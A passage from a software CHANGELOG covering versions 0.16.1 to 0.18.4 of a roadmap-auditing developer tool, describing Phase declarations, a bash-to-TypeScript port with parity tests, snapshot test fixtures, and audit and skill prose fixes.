- **`## PHASE_INVARIANTS` check** validates declared Phases without crashing on malformed input. Rules: Phase declares ≥2 Groups; each listed Group has a matching `## Group N` heading; the Group list is sequential ascending integers (no gaps); no Group number is claimed by two Phases; each scaffolding-contract path resolves with `test -f` (or glob match for paths containing `*`). Malformed Phase blocks (missing `**End-state:**` or `**Groups:**`) emit one warn per missing field rather than failing the audit. All findings are `STATUS: warn` — informative, not gating.
- **Vocab-lint PHASE state** — fourth state in the existing `check_vocab_lint` machine alongside TOPLEVEL/GROUP/FUTURE. Entered by `^## Phase \d+:`, exited by the next `## ` heading. Inside PHASE state the word "phase" is allowed; everywhere else it remains banned (the strict ban is the whole point — it stops "phase" from creeping back in as project-management noise).
- **Phase 1 declared in `docs/ROADMAP.md`** — wraps Groups 1-4 (Bun Test Migration) with end-state, sequential Groups list, and scaffolding contract. Groups 5-6 stay standalone (no shared end-state).
- **8 new audit snapshot fixtures** under `tests/roadmap-audit/`: `phase-happy/`, `phase-no-phases/`, `phase-malformed-missing-endstate/`, `phase-malformed-missing-groups/`, `phase-listed-group-missing/`, `phase-double-claimed-group/`, `phase-scaffolding-missing-file/`, `vocab-phase-banned/`. Existing 14 fixtures gained the new `## PHASES STATUS: skip` block via mass `UPDATE_SNAPSHOTS=1` regen — diff is a constant ~10 lines per fixture.

### Changed (`/roadmap` skill prose)
- **Phase added to vocabulary section.** Notes the audit's `check_phases` and `check_phase_invariants` validate declared Phases and points readers to `docs/designs/roadmap-phases.md` for grammar. Most projects don't need Phases — declare one only when 2+ sequential Groups together deliver one named end-state no single Group ships.
- **Init/restructure asks "do these Groups deliver one feature?"** When a structural proposal includes 2+ sequential Groups, one extra AskUserQuestion confirms whether a Phase wraps them. Default no Phase. Sequential Groups linked only by file collision (e.g., Groups 5→6) are not a Phase.
- **Phase-context hint at the top of every `/roadmap` run.** When the audit's PHASES row reports `state=in_flight`, prose prints one line: "Phase N (Title) in flight: current_group=M, all_groups=[...]. Mid-Phase ships default to PATCH; when the last Group lands, /ship will recommend MINOR." When `state=complete`, the line tells the user that the next `/ship` is phase-closing and to pick MINOR at Step 12.
- **Step 6 Version Recommendation gains a Phase-aware default.** Phase-closing → recommend MINOR; mid-Phase → recommend PATCH. Both defaults are overridable — phase that ends in cleanup/migration may still be PATCH; mid-Phase Group with independent user-visible value can be MINOR. The 4-digit version scheme is unchanged; this only nudges the recommendation surface.

## [0.18.4] - 2026-04-29

### Added (Group 1, Track 1A — Bun Test Toolchain)
- **`bun test` now runs alongside the existing bash suites.** `package.json` declares `engines.bun >=1.0` and `scripts.test = "bun test tests/"`. `tsconfig.json` configures strict ESM + `types: ["bun"]` for IDE/typecheck. `/ship` runs both bash and bun suites together; the full set still completes in ~65 seconds. Run `bun run test` for the bun-only entry point during local development.
- **`src/audit/lib/source-tag.ts` (NEW) — TypeScript port of `bin/lib/source-tag.sh`.** Seven pure-function string transforms: `parseSourceTag`, `normalizeTitle`, `computeDedupHash`, `routeSourceTag`, `validateTagExpression`, `extractTagFromHeading`, `extractTitleFromHeading`. Flat camelCase named exports, `Result<T, Reason>` discriminated union for parse and validate failures (preserves the bash `MALFORMED_TAG` / `UNKNOWN_SOURCE` / `INJECTION_ATTEMPT` security taxonomy). The TS port runs ~10× faster than the bash original and unblocks the Group 2 TypeScript port of `bin/roadmap-audit`. The bash version stays in place — Track 2A retires it once `bin/roadmap-audit` consumes the TS module.
- **`tests/source-tag.test.ts` (NEW) — 118 tests / 216 expects, full coverage.** Includes 11 parse, 9 normalize, 5 hash, 7 validate, and 7 extractor ports of the existing bash assertions, plus a 25-row table-driven routing matrix covering all 24 canonical (source, severity) tuples per `docs/source-tag-contract.md`, plus tightened `INJECTION_ATTEMPT` vs `MALFORMED_TAG` reason-code asserts (now requires the specific reason, not "either"), plus 30 byte-exact bash-parity hash fixtures.
- **`tests/fixtures/source-tag-hash-corpus.json` (NEW) — REGRESSION-CRITICAL byte-exact bash parity oracle.** 30 inputs (ASCII, em-dashes, smart quotes, CJK / Cyrillic / Arabic, trailing-metadata sentinels, edge boundaries, internal control chars `\t`/`\n`/`\r`/`\v`/`\f`) each paired with the bash `compute_dedup_hash` output. The TS port asserts byte-exact match. Manifest header records `bash --version`, `uname`, `LC_ALL=C`, the byte-input contract (`Buffer.from(normalized, 'utf8')` for `printf '%s'` parity), and the generator command — so any future regen on a different machine is auditable.
- **`scripts/regen-source-tag-corpus.sh` (NEW).** Forces `LC_ALL=C` before sourcing `bin/lib/source-tag.sh` so corpus regeneration on a non-C locale can't embed locale-dependent hashes. Idempotent — re-run after touching either implementation, then `git diff tests/fixtures/` shows hash drift.

### Fixed (`src/audit/lib/source-tag.ts` — bash parity)
- **`normalizeTitle` now matches bash byte-for-byte on inputs containing internal whitespace control chars.** First implementation collapsed `[\t\n\v\f\r ]+` to a single space, but bash `tr -s '[:space:]'` only squeezes runs of *identical* whitespace chars (`\t \t` stays as `\t \t`), and `sed` is line-based so leading/trailing trim runs per newline-separated segment, not over the whole string. Adversarial review caught the divergence pre-merge: `"line1\nline2"` was hashing differently in TS vs bash. Three-part fix: (1) sentinel-strip regexes use the `m` flag and exclude `\n` from the whitespace class, so per-line semantics match `sed`; (2) whitespace squeeze keys off a backref (`/([\t\n\v\f\r ])\1+/g`) instead of a flat alternation; (3) trailing newlines are stripped from the final output to mirror bash `$(...)` command-substitution semantics. Locked in by 7 new corpus fixtures with internal control chars.
- **Stale comment in `scripts/regen-source-tag-corpus.sh`.** Header claimed "pure bash + python3 fallback" but the script always shells out to `python3` for JSON escaping. Comment now says what the code actually does.

### Changed (CLAUDE.md)
- **`## Testing` section names both suites explicitly.** Spells out that `/ship` runs `./scripts/test-*.sh` AND `bun run test`. Documents `./scripts/regen-source-tag-corpus.sh` as the procedure for regenerating the byte-exact bash hash corpus when `bin/lib/source-tag.sh` semantics change.

## [0.18.3] - 2026-04-29

### Added
- **`docs/designs/roadmap-phases.md`.** Optional outer envelope for sequential Groups that together deliver one named end-state (e.g. "all bash test scripts deleted; bun is sole runner" across Groups 1–4 of `bun-test-architecture.md`). Reviewer-facing legibility fix: PR review tools were over-flagging dead-code between Group PRs because they couldn't see future Groups; declaring a Phase + scaffolding contract in ROADMAP.md makes intentional forward-references visible. Single-source affiliation (Phase block lists `Groups: ...`; no per-Group tag), audit emits a new `## PHASES` section + `PHASE_INVARIANTS` check (≥2 Groups, listed Groups exist, sequentiality, no double-claim, scaffolding `test -f`, malformed-block warns). Vocab-lint gains a fourth state (`PHASE`) so the existing "phase" ban stays strict outside structured Phase declarations. Versioning gets a *recommendation* surface only — `/roadmap` freshness scan suggests MINOR on phase exit and PATCH mid-Phase; no rule becomes mechanical, human confirms at `/ship` time. Implementation deferred to a future Track; `[design]` TODO captured for direct state-machine unit tests post-bun-port. Single-repo scope: `bin/roadmap-audit` and `skills/roadmap.md` only — `/ship`, `/review`, `/plan-eng-review` (gstack proper) untouched. Reviewed via `/plan-eng-review` with codex outside voice; review report embedded at the bottom of the design doc.

## [0.18.2] - 2026-04-29

### Changed (`/roadmap` skill prose)
- **Stable IDs scoped to completed work.** Old prose said "Track 1A is Track 1A forever. Renumbering is forbidden outside canonical resets" — too absolute, and "canonical resets" was undefined. The actual rule is narrower: only ✓ Complete work has locked IDs (CHANGELOG, PROGRESS, commit references are load-bearing). Upcoming work is renumberable when priority shifts. Without this scoping, /roadmap left stale upcoming Groups in place and appended new priorities at the bottom — visually misleading vs execution order. Surfaced dogfooding the bun-test-architecture restructure on this repo: when the user said "prioritize this ahead of everything else", the skill's response was to add Groups 3–6 and pause Groups 1–2, then needed correction to renumber. Fixed at `skills/roadmap.md:178` and `:259`.
- **Pre-flight banned in single-Track Groups.** New constraint: Pre-flight exists to serialize shared-infra *before* parallel Tracks within a Group. A single-Track Group has nothing to parallelize against — fold the work into the single Track instead. If a second Track is added later, that's the moment to consider re-extracting shared-infra into Pre-flight. Surfaced same restructure run: an initial Group 2 had `Pre-flight [1] (coverage-gap fixtures) + Track 2A (TS port)`, which is the exact anti-pattern.
- **"Paused" state removed.** Earlier session prose invented a "⏸ Paused" status for Groups whose execution was deferred behind another chain. Not a real state in the model — a Group is either active (runs when DAG deps are met), ✓ Complete (shipped), or in Future (deferred to a later phase). Sequencing comes from the adjacency list, not from status labels. ROADMAP.md and PROGRESS.md cleaned up to reflect this.

### Added (audit)
- **`STYLE_LINT` advisory: Pre-flight in single-Track Groups.** Encodes the new skill rule into `bin/roadmap-audit` so future restructures get caught at apply-time instead of relying on the prose getting read. New parser state `_GROUP_HAS_PREFLIGHT` (kv: "1=1 5=1") set when a Group's `**Pre-flight**` subsection is seen during `_parse_roadmap`. Check skips ✓ Complete Groups (historical structure, not actionable) and 0-Track Groups (already covered by STRUCTURE). Emits: "Group N: Pre-flight subsection in a single-Track Group is artificial separation — fold into Track NA". New snapshot fixture `tests/roadmap-audit/preflight-single-track/` covers positive (single-Track + Pre-flight → warn) and negative (multi-Track + Pre-flight → no warn) cases in one ROADMAP. Existing 14 fixtures unchanged (none used Pre-flight previously). 15 snapshot tests pass.
- **`docs/designs/bun-test-architecture.md`.** Captures the toolchain decision (bun + TypeScript, not Python), goal-state layout, four-phase migration, and risks. Drives the next chunk of execution work as Groups 1–4 in the roadmap (port `bin/roadmap-audit` from 3,495 lines of bash to compiled bun binary; migrate `scripts/test-*.sh` to `tests/*.test.ts` under `bun test --concurrent`; adopt gstack proper's leverage patterns — touchfiles diff selection, eval persistence + budget regression, LLM-as-judge, audit-compliance).

### Changed (roadmap restructure)
- **Active priority becomes Groups 1–4: bun + TypeScript test infrastructure.** Per the design doc, four sequential Groups (toolchain bootstrap → TS port of `bin/roadmap-audit` → test runner migration + invariants → leverage patterns). Existing install-pipeline and distribution work renumbered to Groups 5–6 (file collisions on `bin/roadmap-audit` would block them mid-port if they ran in parallel). 13 tasks total across 6 groups, 8 tracks. KILLs the "per-line bash loops perf" TODO (subsumed by Group 2's TS port).

## [0.18.1] - 2026-04-28

### Changed (test infrastructure)
- **`/ship` test phase: 5–7 minutes → ~50 seconds.** `scripts/test-roadmap-audit.sh` was a 4,554-line bash file with 436 hand-written grep assertions over `bin/roadmap-audit`. It dominated `/ship` runtime (~5–7 min just for that one suite). Replaced with a 124-line snapshot test runner and 14 fixture directories under `tests/roadmap-audit/`. Each fixture is `files/` (committed test inputs) + optional `args` (extra flags) + `expected.txt` (canonical audit stdout, path-normalized to `<TMPDIR>`). The runner cps fixtures into a tmp git repo, runs `bin/roadmap-audit`, and diffs against `expected.txt`. To accept intentional behavior changes: `UPDATE_SNAPSHOTS=1 ./scripts/test-roadmap-audit.sh`, then review the diff in `git diff tests/roadmap-audit/`.
- **Coverage gain, not loss.** Snapshots capture the full audit output (every section, every finding, every status), so any change to any check shows up as a snapshot diff in PR review. Hand-written grep assertions only covered what someone thought to assert. The old design fought the implementation — bash markdown parsing breaks on edge cases, so 436 assertions were the safety net. Snapshot diffs replace that net with a finer one.
- **Failure modes verified.** Drift is reported as a unified diff with a `run UPDATE_SNAPSHOTS=1 to accept` hint. Missing `expected.txt` reports a clear seed instruction. Both paths exit 1.

### Added
- `tests/roadmap-audit/` — 14 fixture directories covering empty repo, canonical good roadmap, vocab violations (state-machine parse, Phase whitelist, strikethrough exemption, case insensitivity), structure violations, size + collisions, scattered TODOs, doc-location, dependencies DAG, in-flight active work, closure-ready (✓ Complete), version staleness, todo-format validation, and `--scan-state` JSON output (with and without `--prompt`).
- `## [manual] Port bin/roadmap-audit out of bash` TODO in `docs/TODOS.md`. Audit is 3,495 lines of bash with ~272 command substitutions per run and a `git log -S` loop in the freshness scan; on this repo's own ROADMAP.md it takes ~70s. Subsumes the existing per-line bash-loop perf TODO. Now a pure binary-perf improvement (snapshot redesign already mitigated the test pain).

## [0.18.0] - 2026-04-28

### Changed (`/roadmap` reassessment redesign)
- **`/roadmap` is now plan reassessment, not inbox drainage.** The four-op precedence chain (REVISE → FRESHNESS → CLOSURE → TRIAGE) is replaced by a single LLM-owned reassessment step that holds the whole picture in mind and proposes a plan diff. v0.17.0 kept judgment in prose but the prose was structured per-op with narrow scope; per-item placement loops never zoomed out to ask "should this set of items reshape the structure?" Dogfood evidence: `/roadmap` on bolt dumped 11 inbox items into a 6-item Pre-flight serial chain mixing 3 distinct themes. Reassessment replaces that with: read everything, identify themes via qualitative judgment (cohesive scope? coherent files? bounded estimate? — no item-count rules), propose a plan diff covering structural changes + closures + placements, present in clusters via AskUserQuestion. The four ops become *kinds of changes the reassessment can propose*, not separate code paths. Greenfield is reassessment with an empty current plan. Closure debt (inbox items tagged `[pair-review:group=N]` or referencing in-flight Track files) blocks ✓ Complete in the same run — Real Done means resolving them first.
- **Hierarchical reassessment for large input.** When the LLM judges the input unwieldy (themes don't cluster on first read, draft proposal has internal contradictions), reassessment splits into Pass 1 Structure → Pass 2 Placement on the *full* picture (not Group-scoped — that loses cross-Group themes). LLM judges when to engage; no numeric threshold.
- **Adversarial-flagged items drive structural decisions.** `[full-review:severity=critical|necessary]` and `[investigate]` items aren't just exempt from batch deferral — they're a strong signal that closure debt exists or that an active Track's scope was wrong. Surface individually in the AskUserQuestion presentation and prioritize in structural/closure proposals.
- **Mid-flight Group reopening forbidden.** A ✓ Complete Group stays ✓ Complete. Hotfix is the only post-ship primitive. Stable IDs and PROGRESS history depend on this.

### Added
- **Structured proposal artifact** at `.context/roadmap/proposal-{ts}.md` — reassessment writes its diff proposal to a markdown file before AskUserQuestion. Three purposes: preview UX (user sees what will be applied), parseable test surface (dogfood fixtures grep section names + counts), audit trail (history of every reassessment in `.context/roadmap/`). Format prose-generated, not bash-emitted — judgment stays in prose.
- **Tightened fast-path predicate.** Fast-path now requires no in-flight Track has files with shipped activity since intro (`signals.git_inferred_freshness == 0`) — guards against the codex-flagged case where clean audit + empty inbox could rubber-stamp a stale plan.
- **Audit-after-apply backstop.** After Step 4 writes ROADMAP.md edits, the audit reruns; if any blocker fires (SIZE, COLLISIONS, STRUCTURE, VERSION, GROUP_DEPS, PARALLELISM_BUDGET), escalate per Escalation Protocol with the diff intact.
- **TODOS.md drain orphan check.** Pre-commit assertion that every item the proposal said to move/kill/defer is gone from `## Unprocessed`. Catches "applied wrong" failure mode.
- **Minimal-cue prompt parsing.** "just triage", "don't restructure", "small pass", "quick cleanup" and synonyms skip structural proposals but still surface closure debt and freshness — correctness can't be overridden by a minimal cue.
- **`scripts/test-skill-protocols.sh` ROADMAP_VERBATIM_BLOCKS.** Three new assertions (fast-path output, proposal artifact path, structural-cluster Hold-scope template) catch drift in load-bearing skill prose.

### Removed
- **`bin/roadmap-place`** deleted. Per-item ranking is no longer on the critical path; reassessment owns placement holistically. Tests removed (the eight roadmap-place test cases in `scripts/test-roadmap-audit.sh`). `roadmap-route` (KEEP/KILL/PROMPT pre-classification) is retained — that's pure mechanics.
- **`bin/roadmap-revise defer-task`** removed. Reassessment uses direct file edits for the trivial defer-to-Future case. `split-track` retained (genuinely complex helper logic worth keeping).

### Notes
- `bin/roadmap-audit` and `bin/roadmap-route` interfaces unchanged.
- Source-tag contract unchanged.
- Stable ID rules, vocabulary discipline, hotfix subsection mechanics, trust boundary on extracted strings — all preserved.

## [0.17.2] - 2026-04-28

### Changed (review-skill TODO framing — kill tunnel vision)

- **`/full-review` and `/pair-review` write TODOs in hedged language** so future implementers re-investigate before fixing instead of treating the original write as gospel. Two failure modes this addresses: (1) parked bugs from `/pair-review` get fixed weeks later from a one-line description ("the spinner is stuck") with no repro path, and the implementer fixes the written symptom rather than the actual bug; (2) `/full-review` reviewer agents emit speculative fixes that read as prescriptions, which then get applied verbatim — and because the agents naturally suggest additive fixes (new validation, new helpers, conformance), the codebase grows on every full review. Both are fixed at the writer side, where it's cheap; downstream `/roadmap` triage and the implementer don't need new behavior.
- **`/pair-review` park flow now captures `Symptom:` + numbered `Repro:` steps** when a bug is parked, with a graceful one-nudge fallback if the user can't reproduce reliably (records `Repro: not reliably reproducible — verify before fixing`). When the bug is promoted to TODOS.md, both fields plus a "re-verify before implementing a fix; if it no longer reproduces, close as resolved" line are written into the entry's Context. The `parked-bugs.md` schema switches `Description:` → `Symptom:` + `Repro:` to match. Triage AskUserQuestion templates in group-completion + Phase 2.5 updated to interpolate `[Bug title]` + the Symptom (the old `[description]` placeholder no longer resolved against the new schema).
- **`/full-review` reviewer-agent prompts gain "subtraction first" guidance** tailored to each agent's bias: the reviewer agent is told to prefer removing the violating caller over making the callee defend; the hygiene agent is told to delete duplicates before extracting helpers; the consistency-auditor is told to consider whether the deviating modules should be deleted before forcing them to conform. Each prompt also frames its output as a starting point for investigation, not a prescription.
- **Agent output field renamed `FIX:` → `HYPOTHESIS:`** in all three `/full-review` reviewer agents. TODOS write template renames `**Proposed fix:**` → `**Hypothesis (untested):**` with an explicit "re-investigate before implementing; the reviewer agent did not verify this direction" trailer. Renames `**Why:**` → `**Description:**` in the same template — "Why" reads as verified causation when read alongside the hedged hypothesis, while "Description" is tonally neutral and matches the agent's actual DESCRIPTION output field.

### Changed (source-tag contract)

- **`docs/source-tag-contract.md` registers `Symptom`, `Repro`, `Description`, and `Hypothesis (untested)`** as recommended attribute bullets, with per-source guidance: observation-source skills (`pair-review`, `investigate`) use `Symptom:` + `Repro:`; reviewer-source skills (`full-review`, `review`) use `Description:` + `Hypothesis (untested):`; manual / `/ship` entries continue to use `Why:`. New "Speculation framing" section documents the rationale (the framing is the fix; field-name parsing is unchanged). Legacy `Why:` and `Proposed fix:` field names remain valid on read since no parser inspects field names — the values pass through verbatim, so old TODOs.md content stays renderable. Examples and grammar updated to match.

### Tests

- All 7 test suites pass: 547+ assertions across `test-roadmap-audit` (216), `test-skill-protocols` (122), `test-test-plan` (61), `test-update` (59), `test-source-tag` (46), `test-test-plan-e2e` (43), and `test-test-plan-extractor`. Field-name renames touch only markdown writer templates and contract documentation; parsers and audit logic are unchanged so no test fixture updates were required.

## [0.17.1] - 2026-04-28

### Fixed
- **`bin/roadmap-audit` `_size_split_suggestion` malformed sed corrupted cluster state.** Line 2018 used `sed "s|${key}|${existing_count}|${key}|${new_count}|"` — `|` was both the `s` delimiter and embedded in the data, so sed parsed everything after the first `${existing_count}` as garbage flags and errored with `unknown option to 's'`. Under `set -euo pipefail` the failed command-substitution silently returned empty, blanking `clusters` on every duplicate-key hit. Effect: oversized tracks with multiple path clusters never emitted the `Split suggestion for NX:` line because `big_count` could never reach 2. The neighboring `grep -oE` lookup at line 2015 had a related fragility — regex metachars in path keys like `(misc)` would also misbehave. Both replaced with a single-pass shell loop using literal-string equality. Surfaced dogfooding `/roadmap` on bolt where Track 12A's 18 tasks always tripped the duplicate path. Regression test: `size: split suggestion fires across 2 path clusters`.

### Changed (FRESHNESS scope expansion)
- **`git_inferred_freshness` now relaxes the 2-commit floor to 1 when the commit message references the enclosing `Track NX`** (case-insensitive, dot in `7A.1`-style IDs escaped). The original 2-commit threshold filtered out the most common ship pattern: a whole Track landing in a single bundled PR shows as 1 commit on each touched file. Surfaced dogfooding `/roadmap` on bolt: Track 7A's bridge-hygiene sweep landed in commit `ceb1593` ("Track 7A bridge-hygiene sweep: dead code, dedupe, document focusBody") on `compose-editor.js`, but the freshness scan reported nothing because there was only one commit since intro. The Track-ID match is high-precision (commit messages that name a Track are almost always shipping that Track), so the false-positive guard isn't needed. Unannotated commits still need 2+ to fire. Updates `skills/roadmap.md` Op: FRESHNESS to enumerate both triggers.

### Added (in-place Track completion marker)
- **`### Track NX: Name ✓ Complete`** is now a recognized Track-completion path, symmetric with the long-standing `## Group N: Name ✓ Complete` Group convention. Parser populates a new `_COMPLETE_TRACKS` state; PARALLELISM_BUDGET (and PARALLELIZABLE_FUTURE), SIZE caps, COLLISIONS, and `max_tracks_per_group` all subtract completed Tracks from their counts and pairings. The collapse-to-italic FRESHNESS step is no longer the only completion path — it's now the *later* lifecycle stage (when the whole Group winds down). Surfaced dogfooding `/roadmap` on bolt: PARALLELISM_BUDGET reported 9 in-flight Tracks against a cap of 4, then suggested "collapse Tracks 12A/12B/12C/12D bodies" as the fix. That conflated a doc-hygiene op (FRESHNESS collapse) with a real concurrency-reduction op — completed Tracks aren't load, and forcing a doc edit before the budget can pass is the wrong remediation. Now: mark them ✓ Complete in place, audit reflects actual concurrency, and the LLM stops generating cosmetic-edit suggestions as budget fixes. PARALLELISM_BUDGET also emits a new `COMPLETE_TRACKS:` line so the exclusion is visible. The `bin/roadmap-audit:2751` advisory line gains a fourth remediation option ("marking shipped Tracks `✓ Complete` (in-place) so they stop counting"). Skill prose at `skills/roadmap.md:205` updated to enumerate both completion paths with guidance on when to use each.

### Tests
- 216 passing (was 209 → 210 with the SIZE regression test → 211 with two new `scan-state: 1 commit + Track-ID match` cases → 216 with five new `track ✓ complete` cases: max_tracks_per_group exclusion, IN_FLIGHT_TRACKS subtraction, COMPLETE_TRACKS line emission, SIZE-cap silent skip, COLLISIONS pairing skip).

## [0.17.0] - 2026-04-28

### Changed (signal-vs-verdict redesign)
- **`/roadmap` skill rewritten around the signal-vs-verdict boundary.** The 1390-line skill is now 510 lines. Helpers (`bin/roadmap-audit`, `bin/roadmap-place`, `bin/roadmap-route`, `bin/roadmap-revise`) emit raw signals only; skill prose composes ops and owns judgment. The previous design pulled too much decision logic into rigid bash — a rule-table emit fed prose that pretended to be neutral but was actually constrained by what the helper had already classified.
- **`bin/roadmap-audit --scan-state`** emits structured signal JSON (`unprocessed_count`, `in_flight_groups`, `origin_total`, `staleness_fail`, `git_inferred_freshness`, `has_zero_open_group` + intent flags). Skill prose composes the ops list (REVISE → FRESHNESS → CLOSURE → TRIAGE) using a 4-row markdown rule table that's visible, overrideable, and easy to change at runtime when the LLM has context the helper doesn't.
- **`bin/roadmap-place` rewritten to emit ranked candidates with a `needs_judgment` flag.** Three patterns: 1 candidate / unambiguous → use directly; 1 candidate / `needs_judgment=1` → sanity-check on-topic-ness; 2+ candidates → judgment-required (typically origin-shipped + non-critical). Prose decides via semantic file-overlap reading instead of literal string equality (the v0.16.x version couldn't see that `components/auth/LoginForm.tsx` overlaps `ui/auth/**`).
- **Track-ref regex made case-insensitive + normalized** in `--scan-state` intent parsing. "track 2a" now matches and emits `track_ref=2A`.

### Added (dogfood-driven framework fixes)
- **`route_source_tag` library function** in `bin/lib/source-tag.sh` — single source of truth for the source-default routing matrix (`KEEP|KILL|PROMPT`). `bin/roadmap-route` is now a thin CLI wrapper around it. Eliminates the previous duplication where the matrix lived in both `docs/source-tag-contract.md` (human-readable) and the helper's `case "$SOURCE" in` block (executable). Updates to either now propagate via the library.
- **`signals.git_inferred_freshness`** in `--scan-state` output — counts active ROADMAP.md tasks where 2+ commits landed on referenced files since the task was introduced. Catches the common "shipped without updating ROADMAP.md" case that the explicit `STALENESS` check missed (`STALENESS` only fires on items with explicit version-tag annotations). The dispatcher rules now OR `staleness_fail` with `git_inferred_freshness >= 1` to trigger the FRESHNESS op. The signal is intentionally a coarse trigger; the per-item user-confirmation gate filters precisely.
- **`[review]` registered as a source tag** for the `/review` skill (pre-landing adversarial review by Claude subagent + codex). Default: KEEP, like `full-review:necessary`. Optional `severity=critical|necessary|nice-to-have|edge-case` mirrors the `full-review` taxonomy. Documented in `docs/source-tag-contract.md`.

### Changed (skill prose convention clarifications)
- **Track-or-Pre-flight completion convention made explicit** in the FRESHNESS op. Pre-flight is structurally a Track-equivalent within a Group, so the same collapse rule applies: when every bullet is done, collapse to a single italic line under the Group heading. Individual task completion (one bullet within an active Track or Pre-flight, siblings still open): delete the bullet and update parent metadata; git log + CHANGELOG/PROGRESS.md preserve the history. The v0.16.x prose was silent on individual task handling, leaving the convention ambiguous.

### Fixed
- **`scripts/test-roadmap-audit.sh` test isolation flake.** The "size: loc cap blocks" assertion hard-coded `=300` but read from the user's `~/.gstack-extend/config`, so anyone with `roadmap_max_loc_per_track=800` saw the test fail. Tests now export `GSTACK_EXTEND_STATE_DIR` to an isolated tmp dir at script start, so user-level config can't bleed into fixtures.
- **Pre-flight 1 (`setup --skills-dir`) removed from ROADMAP.md** (shipped in v0.16.0). FRESHNESS scan proof point — the inferred-freshness signal correctly detected the shipped work; per-item review confirmed via git log inference.
- **`docs/designs/roadmap-revamp-smart-dispatcher.md` archived** to `docs/archive/` (v0.8.4 reference, current v0.17.0). ARCHIVE_CANDIDATES audit recommendation honored.

### Tests
- 376 passing total (was 327 at v0.16.2): 46/46 source-tag (was 37, +9 for `route_source_tag` matrix coverage and `[review]` parse), 208/208 audit (was 206, +2 for `git_inferred_freshness` fires/doesn't), 122/122 protocols.

## [0.16.2] - 2026-04-24

### Fixed (post-/review polish)
- **Cycle render duplicated the closing node** (`1A → 1B → 1B → 1A` instead of `1A → 1B → 1A`). Stack already ended at the current node; appending `${node}|→|${dep}|` repeated it. Cosmetic only — detection still fired — but the rendered string was misleading.
- **Same cycle reported under multiple rotations.** A 2-node cycle 1A↔1B emitted both `1A → 1B → 1A` and `1B → 1A → 1B` because DFS started from every root. New `_canonicalize_cycle` helper rotates the node list to lex-smallest-first before dedup, so all rotations of one cycle map to one canonical entry. Direction is preserved (3-node cycle 1A→1C→1B→1A stays 1A→1C→1B→1A, not the reverse).
- **Empty VERSION file emitted misleading diagnostic** (`No VERSION file or pyproject.toml version found` — the file exists). `read_current_version` now returns exit code 2 for the empty-file case; `check_version` emits a distinct `VERSION file exists but is empty` message with the recovery hint. No silent fallback to pyproject — the user clearly intended VERSION as the source, so misconfiguration must be visible.
- **`set -e` interaction**: callers of `read_current_version` use the `_ver_pair=$(...) || _rc=$?` idiom so a non-zero return doesn't abort the script under `set -euo pipefail`.

### Changed
- **Intra-group `Depends on: Track NX` is now the canonical serialization signal (full fix for #3 from the roadmap-skill feedback).** COLLISIONS skips any pair (A, B) where one Track transitively depends on the other; STYLE_LINT no longer warns on intra-group `Depends on:` (it's a valid DAG expression, not a structural bug). Authors can now write three `cli.py` Tracks with pair-wise `Depends on: Track 1A` / `Depends on: Track 1B` and have COLLISIONS accept it without needing a Group-level annotation. `_serialize: true_` survives as shorthand for "every Track depends on its predecessor in document order" — equivalent to writing `Depends on:` on each non-first Track, expanded into implicit edges at parse time. Replaces the v0.16.1 opt-in-only escape hatch with full DAG semantics.
- **VOCAB_LINT demoted from blocker (`STATUS: fail`) to advisory (`STATUS: warn`) — issue #5.** VOCAB_LINT is a style check, not a correctness check. Emitting `fail` made the skill treat style nitpicks as indistinguishable from real correctness bugs (missing docs, malformed headings, cycles), and CC rewrote prose to conform rather than overriding obvious false positives like "items cluster around X" (cluster-as-verb, not the nominal ban). Advisory findings can be overridden with a one-sentence rationale in the commit message or PR description — the run is `DONE_WITH_CONCERNS`, not `BLOCKED`. Severity-rollup in skills/roadmap.md updated: VOCAB_LINT moved from the blocker list to the advisory list.

### Added
- **`_TRACK_DEPS` parser state + transitive closure (`_track_depends_on`) + cycle detection (`_detect_track_dep_cycles`).** Intra-group `Depends on: Track NX` is stored as directed edges; `_serialize: true_` is expanded into implicit edges so downstream logic is annotation-agnostic. Cycles surface in `STYLE_LINT` (`Dep cycle in intra-Group track graph: 1A → 1B → 1A — remove or invert one edge to break the cycle`). DFS-based with a bounded visited set (max_tracks_per_group makes this cheap).
- **Advisory-override guidance in `skills/roadmap.md`.** New "Advisory vs blocking" block under "Interpreting audit findings" documents that `STATUS: warn` findings can be overridden with rationale (concrete example: cluster-as-verb false positive), not slavishly fixed. Closes the meta-issue behind #5 — the skill didn't clearly communicate that advisory checks are not hard gates.

### Tests
- `scripts/test-roadmap-audit.sh` grows 182 → 185 assertions. v0.16.1's `serialize-baseline` fixture (two tracks with `Depends on:` both on `cli.py`, asserted COLLISIONS fail) was semantically wrong under the new DAG rules — rewritten into a proper suite: `dag-no-deps-collides` (real collision, COLLISIONS fails), `dag-direct-dep` (intra-group Depends on auto-serializes), `dag-transitive` (A → B → C covers A-C pair), `dag-serialize-shorthand` (`_serialize: true_` still works), `dag-cycle` (cycle detection warns). The `style_lint: same-Group Depends on warns` test flipped to `style_lint: intra-Group Depends on is valid DAG (no warn)`. New `vocab_lint: violations emit advisory (warn), not fail` test locks in the severity demotion.

## [0.16.1] - 2026-04-24

### Fixed
- **Compact bold-form entries (`- **[tag] Title** — body`) silently ignored by `/roadmap`.** Both UNPROCESSED and TODO_FORMAT now count and flag the compact form. Near-miss: an 11-item inbox written in this shape would have reported "0 unprocessed" and exited with no action. Compact entries surface as `MALFORMED_HEADING: compact bold-form entry ... — rewrite as '### [tag] Title'` and drive `STATUS: found` on UNPROCESSED so the skill can't early-exit "empty".
- **STYLE_LINT rejecting `_Depends on:_` annotations with trailing prose.** `_Depends on: Group 5 (Auto-command) landing first before anything else_` is now accepted — the parser captures the leading `Group N (Name)` for identity + anchor and treats trailing clauses as commentary. Previously the audit dropped the annotation as "unparseable" and surfaced a false STYLE_LINT warning.

### Added
- **`pyproject.toml` as a version source.** For Python projects whose source of truth is `[project] version = "..."` (or `[tool.poetry] version`), the audit reads the version directly from `pyproject.toml` — no parallel VERSION file required. The VERSION section now emits a `SOURCE:` line (`VERSION` or `pyproject.toml`) and TAXONOMY stops flagging `VERSION: missing` when a pyproject version is present. VERSION file still wins when both exist. Helper: `read_current_version` emits `<version>|<source>` with consistent fallback across VERSION/TAXONOMY/ARCHIVE_CANDIDATES/STALENESS.
